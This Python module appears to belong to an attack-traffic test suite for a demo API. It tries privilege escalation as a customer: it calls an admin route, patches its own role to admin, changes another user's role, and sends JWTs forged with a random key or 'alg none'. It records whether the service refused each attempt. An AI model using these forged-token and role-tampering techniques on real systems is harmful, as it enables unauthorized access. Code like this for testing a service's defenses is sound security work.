"""Privilege escalation: admin route as customer, role field, admin role change on another user, forged tokens.

Forged tokens use a random key or alg none, with claims copied from a real customer and role set to admin.
The key is never stored or printed.
"""
import base64
import hashlib
import hmac
import json
import os
import time
import uuid

from traffic.attacks._common import Actors, Api, outcome, variant

ATTACKER = "u-acme-c1"
VICTIM = "u-acme-c2"


def _b64(data: bytes) -> str:
    return base64.urlsafe_b64encode(data).rstrip(b"=").decode()


def forge(alg: str, key: bytes) -> str:
    now = int(time.time())
    claims = {"iss": "horkos-demo-api", "aud": "horkos-demo", "iat": now, "exp": now + 600,
              "sub": ATTACKER, "company": "acme", "role": "admin", "sid": uuid.uuid4().hex, "jti": uuid.uuid4().hex}
    signing_input = f"{_b64(json.dumps({'alg': alg, 'typ': 'JWT'}).encode())}.{_b64(json.dumps(claims).encode())}"
    if alg == "none":
        return signing_input + "."
    return f"{signing_input}.{_b64(hmac.new(key, signing_input.encode(), hashlib.sha256).digest())}"


def run(api: Api | None = None) -> dict:
    api = api or Api()
    actors = Actors(api)
    me = actors.token(ATTACKER)
    variants = []

    r = api.request("GET", "/admin/orders", token=me)
    variants.append(variant("admin route as customer", r.refused, r.ok))

    def role_of(tok: str) -> str | None:
        resp = actors.api.probe("GET", "/me", token=tok)
        return resp.body.get("role") if resp.ok and isinstance(resp.body, dict) else None

    # Harm = role became admin during this attack (a role already admin from an earlier run is not new harm).
    own_before = role_of(me)
    r = api.request("PATCH", "/me", token=me, json={"role": "admin"})
    variants.append(variant("role field on own profile", r.refused,
                            own_before != "admin" and role_of(me) == "admin"))

    victim_tok = actors.token(VICTIM)
    victim_before = role_of(victim_tok)
    r = api.request("PATCH", f"/admin/users/{VICTIM}/role", token=me, json={"role": "admin"})
    variants.append(variant("admin role change on another user", r.refused,
                            victim_before != "admin" and role_of(victim_tok) == "admin"))

    for alg, key in (("HS256", os.urandom(32)), ("none", b"")):
        r = api.request("GET", "/me", token=forge(alg, key))
        variants.append(variant(f"forged token alg {alg}", r.refused, r.ok))

    return outcome(variants, api)
